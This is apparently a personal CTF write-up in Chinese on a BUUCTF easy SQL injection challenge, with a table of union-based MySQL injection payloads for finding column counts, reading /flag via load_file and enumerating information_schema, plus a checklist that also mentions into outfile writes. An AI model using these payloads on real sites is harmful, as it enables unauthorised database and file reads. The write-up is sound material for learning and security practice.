# 2026-11-12 WEB · 注入的两条最短路径：load_file 与 union 爆库表

## 题目

- 来源 / 题型 / 难度：BUUCTF · BUU SQL COURSE 1 / SQL注入-1 / Easy

## 信号清单

1. `content_detail.php?id=1` 回显变化 → 字符型注入，先试 `and 1=2` 看页面差异。
2. 后台是 MySQL 且有文件读权限 → **不必爆表**，直接 `load_file('/flag')`。
3. `SQL注入-1` 的 `id=0' union select` 回显位能放字符串 → 先爆 `database()`，再 `information_schema`。

## 验证过程

| 步骤 | payload | 结果 |
|---|---|---|
| 判列数 | `id=1 order by 3` | 3 列报错 → 2 列 |
| 判回显位 | `id=0 union select 1,2` | 2 在页面回显 |
| 读文件 | `id=0 union select 1,load_file('/flag')` | 直接出 flag |
| 爆库表 | `id=0 union select 1,group_concat(table_name) from information_schema.tables where table_schema=database()` | 得到 `note` 表 |
| 取字段 | `union select 1,group_concat(column_name) from information_schema.columns where table_name='note'` | `fl4g` |
| 取数据 | `union select 1,fl4g from note` | flag |

## 弯路

- 先花时间爆 `information_schema` 才想到 `load_file` —— **MySQL 题第一问应该是「能不能读文件」**，成本 1 个请求，收益是省掉 6 个请求。
- `id=0` 而不是 `id=1`：让原查询返回空，回显位才是你注入的内容，避免被原数据挤掉。

## 沉淀

> 注入三问，按成本排序：① 能不能 `load_file` 读 /flag？② 能不能 `into outfile` 写？③ 才轮到爆库表。
> `id=0 union select` 是拿回显位的标准写法；`order by N` 判列数比 `union select 1,2,3...` 快。
